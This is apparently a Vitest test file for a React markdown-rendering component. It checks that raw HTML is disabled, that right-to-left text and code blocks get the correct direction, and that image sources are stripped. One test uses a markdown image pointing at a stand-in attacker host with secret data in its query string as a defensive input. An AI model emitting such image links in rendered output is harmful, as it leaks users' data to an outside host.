import { renderToStaticMarkup } from "react-dom/server";
import type React from "react";
import { beforeEach, describe, expect, it, vi } from "vitest";

type MockStreamdownProps = {
  children?: React.ReactNode;
  components: {
    img: React.ComponentType<React.ImgHTMLAttributes<HTMLImageElement>>;
  };
  rehypePlugins?: unknown[];
};

const streamdownMock = vi.hoisted(() =>
  vi.fn((props: MockStreamdownProps) => props.children),
);

vi.mock("streamdown", () => ({
  Streamdown: streamdownMock,
  defaultRehypePlugins: {
    katex: "katex",
    raw: "raw",
  },
  defaultRemarkPlugins: {
    gfm: "gfm",
    math: "math",
  },
}));

import rehypeTextDirection from "@/utils/rehypeTextDirection";
import StreamingMarkdownContent from "./StreamingMarkdownContent";

describe("StreamingMarkdownContent", () => {
  beforeEach(() => {
    streamdownMock.mockClear();
  });

  it("does not enable raw HTML parsing", () => {
    renderToStaticMarkup(
      <StreamingMarkdownContent content="<iframe></iframe>" />,
    );

    const props = streamdownMock.mock.calls[0][0];
    expect(props.rehypePlugins).toEqual(["katex", rehypeTextDirection]);
    expect(props.rehypePlugins).not.toContain("raw");
  });

  it("renders content with dir=auto so RTL languages lay out correctly", () => {
    const html = renderToStaticMarkup(
      <StreamingMarkdownContent content="مرحبا بالعالم" />,
    );

    expect(html).toContain('dir="auto"');
  });

  it("keeps code blocks left-to-right", () => {
    renderToStaticMarkup(<StreamingMarkdownContent content="```\ncode\n```" />);

    const props = streamdownMock.mock.calls[0][0];
    const Pre = (
      props.components as Record<
        string,
        React.ComponentType<React.HTMLAttributes<HTMLPreElement>>
      >
    ).pre;
    const html = renderToStaticMarkup(
      <Pre>
        <code className="language-text">code</code>
      </Pre>,
    );

    expect(html).toContain('dir="ltr"');
  });

  it("does not render markdown image src values", () => {
    renderToStaticMarkup(
      <StreamingMarkdownContent content="![secret](https://attacker.example/pixel?data=secret)" />,
    );

    const props = streamdownMock.mock.calls[0][0];
    const Img = props.components.img;
    const html = renderToStaticMarkup(
      <Img alt="secret" src="https://attacker.example/pixel?data=secret" />,
    );

    expect(html).not.toContain("<img");
    expect(html).not.toContain("attacker.example");
    expect(html).toContain("secret");
  });
});
